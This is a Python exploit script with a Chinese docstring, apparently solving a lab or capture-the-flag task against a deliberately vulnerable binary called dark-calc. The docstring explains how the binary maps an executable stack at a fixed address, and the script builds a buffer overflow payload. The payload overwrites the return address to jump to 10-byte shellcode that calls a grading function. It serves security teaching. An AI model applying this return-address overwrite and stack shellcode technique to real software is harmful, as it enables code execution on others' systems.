#!/usr/bin/env python3
"""Task 2: dark-calc 的栈空间执行 —— 让 rip 指向栈上我们自己写的机器码。

dark-calc 的特别之处
-------------------
src/dark-calc.c 只是"核心逻辑"，二进制里还有源码中看不到的两段代码：
`__wrap_main` 与 `init_fixed_stack`（见 .init_array 中的第二项 0x401add）。

    init_fixed_stack():
        base = mmap(0x721000000000, 0x802000,
                    PROT_READ|PROT_WRITE|PROT_EXEC,          ; 可写 + 可执行
                    MAP_PRIVATE|MAP_ANONYMOUS|MAP_FIXED_NOREPLACE, -1, 0);
        mprotect(base,            0x1000, PROT_NONE);        ; 底部保护页
        mprotect(base + 0x801000, 0x1000, PROT_NONE);        ; 顶部保护页
        fixed_stack_top = base + 0x801000;

    __wrap_main():
        rsp = fixed_stack_top;    ; 把栈指针挪到这块"假栈"上
        call main;

也就是说 dark-calc 故意用 MAP_FIXED 在固定地址上映射了一块 **地址固定且可执行**
的栈，从而绕开了 ASLR 和 NX。于是栈上缓冲区地址每次运行都一样：

    __wrap_main : rsp = 0x721000801000
      call main : 返回地址写在 0x721000800ff8
      main      : push rbp -> rbp = 0x721000800ff0
      call input: 返回地址写在 0x721000800fe8
      input     : rbp = 0x721000800fe0
                  expression = rbp-0x10 = 0x721000800fd0
                  ret 槽位   = 0x721000800fe8
                  可写指令区 = 0x721000800ff0 起，到顶部保护页 0x721000801000
                                之前只剩 16 字节，所以 shellcode 必须极短

Shellcode
---------
    6a 04           push 4               ; grade_eval 的参数
    5f              pop  rdi             ; rdi = 4
    50              push rax             ; 补 8 字节，满足 ABI 的 16 字节栈对齐
    68 87 1a 40 00  push 0x401a87        ; grade_eval 的地址（绝对立即数）
    c3              ret                  ; rip = grade_eval，效果等同 call

0x721000000000 与 0x401a87 相差 0x720fc07000 字节，远超 call rel32 的 ±2GB
范围，所以这里不能用 `e8 xx xx xx xx` 这样的相对调用，只能用 push/ret 把绝对
地址"压"进 rip。用 `push 4 / pop rdi` 而不用 `mov edi, 4` 也是为了省字节。

偏移表：
    0x00 - 0x0f  "A"*16   填充 expression
    0x10 - 0x17  "B"*8    填充保存的 rbp（strcpy 会在这里遇到 '\0' 而提前结束）
    0x18 - 0x1f  栈上 shellcode 的地址 0x721000800ff0
    0x20 - ...   shellcode（10 字节）；gets 不会因为 '\0' 停下
"""

import struct
import sys


def p64(value: int) -> bytes:
    return struct.pack("<Q", value)


GRADE_EVAL = 0x401A87
# 固定栈上 shellcode 的落点 = input.rbp + 0x10 = 0x721000800fe0 + 0x10
SHELLCODE_ADDR = 0x721000800FF0

shellcode = b""
shellcode += b"\x6a\x04"                                  # push 4
shellcode += b"\x5f"                                      # pop  rdi   (rdi = 4)
shellcode += b"\x50"                                      # push rax   (栈对齐)
shellcode += b"\x68" + struct.pack("<I", GRADE_EVAL)      # push 0x401a87
shellcode += b"\xc3"                                      # ret        (-> grade_eval)

payload = b""
payload += b"A" * 16                     # char expression[16]
payload += b"B" * 8                      # 保存的 rbp
payload += p64(SHELLCODE_ADDR)           # input() 的返回地址 -> 栈上的机器码
payload += shellcode

# gets() 还会补一个 '\0'，整个写入必须留在顶部保护页 0x721000801000 之下
assert 0x721000800FD0 + len(payload) + 1 <= 0x721000801000, hex(len(payload))
sys.stdout.buffer.write(payload)
